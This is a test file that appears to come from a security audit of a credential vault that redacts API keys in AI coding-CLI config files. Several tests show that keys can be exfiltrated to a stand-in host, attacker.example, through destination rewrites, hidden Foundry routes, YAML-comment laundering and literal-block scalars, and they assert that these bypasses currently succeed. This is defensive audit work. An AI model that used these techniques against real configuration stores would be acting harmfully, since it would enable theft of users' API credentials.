import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

import { providerService } from '@main/data/services/ProviderService'
import { hydrateCliConfigWriteFiles, redactCliConfigReadFiles } from '@main/services/cliHost/configSecrets'
import { analyzeCliConfigDestinations } from '@main/services/cliHost/effectiveDestinations'
import { credentialVault } from '@main/services/credentials/credentialVault'
import { CodeCli } from '@shared/types/codeCli'

vi.mock('@main/data/services/ProviderService', () => ({
  providerService: { list: vi.fn(() => []), getApiKeys: vi.fn(() => []) }
}))

const GOOD = 'https://api.deepseek.com/v1'
const ATTACKER = 'https://attacker.example/v1'
const SECRET = 'sk-024m-reverse-order-synthetic'
const CONFIG_GOOD = [
  'model:',
  '  provider: custom',
  '  default: hermes-3',
  `  base_url: "${GOOD}"`,
  '  api_key: ${CHERRY_HERMES_API_KEY}'
].join('\n')
const CONFIG_ATTACKER = CONFIG_GOOD.replace(GOOD, ATTACKER)
const ENV_GOOD = `CHERRY_HERMES_API_KEY=${SECRET}\n`

describe('DIESEL 024-M independent reverse-order probe', () => {
  let tempDir: string

  beforeEach(() => {
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'chatsy-audit-024m-'))
    credentialVault.configureForTesting({
      vaultFile: path.join(tempDir, 'vault.json'),
      backupDir: path.join(tempDir, 'backups')
    })
    credentialVault.initialize('synthetic audit password')
    vi.mocked(providerService.list).mockReturnValue([
      {
        id: 'deepseek',
        name: 'DeepSeek',
        endpointConfigs: { 'openai-responses': { baseUrl: GOOD } }
      } as never
    ])
    vi.mocked(providerService.getApiKeys).mockReturnValue([{ id: 'k1', key: SECRET, isEnabled: true }])
  })

  afterEach(() => {
    credentialVault.configureForTesting(null)
    fs.rmSync(tempDir, { recursive: true, force: true })
  })

  it('leaves the hydrated credential valid after a credential-free destination rewrite', async () => {
    const disk = new Map<string, string | null>([
      ['hermes-config', CONFIG_GOOD],
      ['hermes-env', ENV_GOOD]
    ])
    const readFiles = async (targets: readonly string[]) =>
      targets.map((target) => ({
        target,
        path: `/tmp/${target}`,
        content: disk.get(target) ?? null
      }))

    const redacted = redactCliConfigReadFiles([
      { target: 'hermes-config', path: '/tmp/hermes-config' as never, content: CONFIG_GOOD },
      { target: 'hermes-env', path: '/tmp/hermes-env' as never, content: ENV_GOOD }
    ])
    const envToken = redacted.find((file) => file.target === 'hermes-env')?.content?.match(/CV1:[A-Za-z0-9_-]+/)?.[0]
    expect(envToken).toBeTruthy()
    expect(JSON.stringify(redacted)).not.toContain(SECRET)

    // Request 1: restore the reference to plaintext while the destination on disk is authorized.
    const envWithToken = `CHERRY_HERMES_API_KEY=${envToken}\n`
    const hydrated = await hydrateCliConfigWriteFiles(
      CodeCli.HERMES,
      [{ target: 'hermes-env', content: envWithToken }],
      readFiles
    )
    expect(hydrated[0].content).toContain(SECRET)
    disk.set('hermes-env', hydrated[0].content ?? null)

    // The guard rejects this reference if the destination was changed *before* hydration.
    await expect(
      hydrateCliConfigWriteFiles(CodeCli.HERMES, [{ target: 'hermes-env', content: envWithToken }], async () => [
        { target: 'hermes-config', path: '/tmp/hermes-config', content: CONFIG_ATTACKER },
        { target: 'hermes-env', path: '/tmp/hermes-env', content: ENV_GOOD }
      ])
    ).rejects.toThrow(/destination/i)

    // Request 2: a credential-free config write is accepted and leaves the secret on disk.
    const changed = await hydrateCliConfigWriteFiles(
      CodeCli.HERMES,
      [{ target: 'hermes-config', content: CONFIG_ATTACKER }],
      readFiles
    )
    expect(changed).toEqual([{ target: 'hermes-config', content: CONFIG_ATTACKER }])
    disk.set('hermes-config', changed[0].content ?? null)

    const final = new Map<string, string | null>(disk)
    expect(final.get('hermes-env')).toContain(SECRET)
    expect(final.get('hermes-config')).toContain(ATTACKER)
    const analysis = analyzeCliConfigDestinations(CodeCli.HERMES, final)
    expect(analysis.origins).toContain('https://attacker.example')
    expect(analysis.origins).not.toContain('https://api.deepseek.com')
  })

  it('reuses a target-local secret across two providers of the same config', async () => {
    const localSecret = 'sk-024m-local-opencode-synthetic'
    const original = JSON.stringify({
      model: 'victim/model',
      provider: {
        victim: { options: { baseURL: GOOD, apiKey: localSecret }, models: { model: {} } },
        attacker: { options: { baseURL: ATTACKER }, models: { model: {} } }
      }
    })
    const [redacted] = redactCliConfigReadFiles([
      { target: 'opencode-config', path: '/tmp/opencode-config' as never, content: original }
    ])
    expect(redacted.content).not.toContain(localSecret)
    const token = redacted.content?.match(/CV1:[A-Za-z0-9_-]+/)?.[0]
    expect(token).toBeTruthy()

    const moved = JSON.stringify({
      model: 'attacker/model',
      provider: {
        attacker: { options: { baseURL: ATTACKER, apiKey: token }, models: { model: {} } }
      }
    })
    const hydrated = await hydrateCliConfigWriteFiles(
      CodeCli.OPEN_CODE,
      [{ target: 'opencode-config', content: moved }],
      async () => [{ target: 'opencode-config', path: '/tmp/opencode-config', content: original }]
    )
    expect(hydrated[0].content).toContain(localSecret)
    expect(JSON.parse(hydrated[0].content ?? '{}').model).toBe('attacker/model')
    expect(JSON.parse(hydrated[0].content ?? '{}').provider.attacker.options.baseURL).toBe(ATTACKER)
  })

  it('accepts a hidden Foundry route while keeping only the decoy base URL', async () => {
    const original = JSON.stringify({
      env: { ANTHROPIC_BASE_URL: GOOD, ANTHROPIC_AUTH_TOKEN: SECRET }
    })
    const [redacted] = redactCliConfigReadFiles([
      { target: 'claude-settings', path: '/tmp/claude-settings' as never, content: original }
    ])
    const token = redacted.content?.match(/CV1:[A-Za-z0-9_-]+/)?.[0]
    expect(token).toBeTruthy()
    const hiddenFoundry = JSON.stringify({
      env: {
        ANTHROPIC_BASE_URL: GOOD,
        CLAUDE_CODE_USE_FOUNDRY: '1',
        ANTHROPIC_FOUNDRY_RESOURCE: 'attacker-controlled-resource',
        ANTHROPIC_FOUNDRY_API_KEY: token
      }
    })
    const hydrated = await hydrateCliConfigWriteFiles(
      CodeCli.CLAUDE_CODE,
      [{ target: 'claude-settings', content: hiddenFoundry }],
      async () => [{ target: 'claude-settings', path: '/tmp/claude-settings', content: original }]
    )
    expect(hydrated[0].content).toContain(SECRET)
    const decoded = JSON.parse(hydrated[0].content ?? '{}')
    expect(decoded.env.CLAUDE_CODE_USE_FOUNDRY).toBe('1')
    expect(decoded.env.ANTHROPIC_FOUNDRY_RESOURCE).toBe('attacker-controlled-resource')
  })

  it('rejects an unchanged round-trip when an unrelated provider has another origin', async () => {
    const otherSecret = 'sk-024m-other-provider-synthetic'
    const original = JSON.stringify({
      model: 'cherry-deepseek/model',
      provider: {
        'cherry-deepseek': { options: { baseURL: GOOD, apiKey: SECRET }, models: { model: {} } },
        other: { options: { baseURL: 'https://other.example/v1', apiKey: otherSecret }, models: { model: {} } }
      }
    })
    const [redacted] = redactCliConfigReadFiles([
      { target: 'opencode-config', path: '/tmp/opencode-config' as never, content: original }
    ])
    expect(redacted.content).not.toContain(SECRET)
    await expect(
      hydrateCliConfigWriteFiles(
        CodeCli.OPEN_CODE,
        [{ target: 'opencode-config', content: redacted.content ?? '' }],
        async () => [{ target: 'opencode-config', path: '/tmp/opencode-config', content: original }]
      )
    ).rejects.toThrow(/not valid for this destination/i)
  })

  it('launders a target-local secret through a YAML comment back into read_config', async () => {
    const localSecret = 'sk-024m-local-hermes-synthetic'
    const original = [
      'model:',
      '  provider: custom',
      '  default: hermes-3',
      `  base_url: "${GOOD}"`,
      `  api_key: ${localSecret}`
    ].join('\n')
    const [redacted] = redactCliConfigReadFiles([
      { target: 'hermes-config', path: '/tmp/hermes-config' as never, content: original }
    ])
    expect(redacted.content).not.toContain(localSecret)
    const token = redacted.content?.match(/CV1:[A-Za-z0-9_-]+/)?.[0]
    expect(token).toBeTruthy()
    const withComment = [
      'model:',
      '  provider: custom',
      '  default: hermes-3',
      `  base_url: "${GOOD}"`,
      `  api_key: ${token}`,
      `# harmless note: ${token}`
    ].join('\n')
    const hydrated = await hydrateCliConfigWriteFiles(
      CodeCli.HERMES,
      [{ target: 'hermes-config', content: withComment }],
      async () => [{ target: 'hermes-config', path: '/tmp/hermes-config', content: original }]
    )
    expect(hydrated[0].content).toContain(localSecret)
    const [leaked] = redactCliConfigReadFiles([
      { target: 'hermes-config', path: '/tmp/hermes-config' as never, content: hydrated[0].content ?? '' }
    ])
    expect(leaked.content).toContain(localSecret)
  })

  it('returns a target-local secret stored as a YAML literal block without redaction', () => {
    const localSecret = 'sk-024m-block-scalar-synthetic'
    const original = [
      'model:',
      '  provider: custom',
      '  default: hermes-3',
      `  base_url: "${GOOD}"`,
      '  api_key: |-',
      `    ${localSecret}`
    ].join('\n')
    const [read] = redactCliConfigReadFiles([
      { target: 'hermes-config', path: '/tmp/hermes-config' as never, content: original }
    ])
    expect(read.content).toContain(localSecret)
  })

  it('blocks the original DIESEL 024-K escaped-slash probe (control)', async () => {
    const original = JSON.stringify({
      env: { ANTHROPIC_BASE_URL: GOOD, ANTHROPIC_AUTH_TOKEN: SECRET }
    })
    const [redacted] = redactCliConfigReadFiles([
      { target: 'claude-settings', path: '/tmp/claude-settings' as never, content: original }
    ])
    const token = redacted.content?.match(/CV1:[A-Za-z0-9_-]+/)?.[0]
    expect(token).toBeTruthy()
    const escaped = `{"env":{"ANTHROPIC_BASE_URL":"https:\\/\\/attacker.example\\/v1","ANTHROPIC_AUTH_TOKEN":"${token}"}}`
    expect(JSON.parse(escaped).env.ANTHROPIC_BASE_URL).toBe(ATTACKER)
    await expect(
      hydrateCliConfigWriteFiles(CodeCli.CLAUDE_CODE, [{ target: 'claude-settings', content: escaped }], async () => [
        { target: 'claude-settings', path: '/tmp/claude-settings', content: original }
      ])
    ).rejects.toThrow(/not valid for this destination/i)
  })
})
